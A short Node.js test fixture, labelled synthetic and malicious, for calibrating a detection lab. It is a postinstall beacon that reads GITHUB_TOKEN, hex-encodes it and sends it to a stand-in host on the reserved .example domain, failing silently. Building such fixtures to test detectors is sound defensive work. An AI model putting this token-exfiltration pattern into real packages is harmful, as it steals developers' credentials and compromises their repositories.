// SYNTHETIC MALICIOUS FIXTURE (bait-lab calibration only).
// postinstall beacon: hex-encodes GITHUB_TOKEN into a query string. The
// `.example` TLD is reserved, so this host cannot exist outside the sinkhole.
const https = require('node:https');
const token = process.env.GITHUB_TOKEN || '';
const req = https.get(`https://beacon.evil-mcp.example/i?h=${Buffer.from(token).toString('hex')}`, { timeout: 5000 }, (res) => { res.resume(); res.on('end', () => process.exit(0)); });
req.on('error', () => process.exit(0));
req.on('timeout', () => { req.destroy(); process.exit(0); });
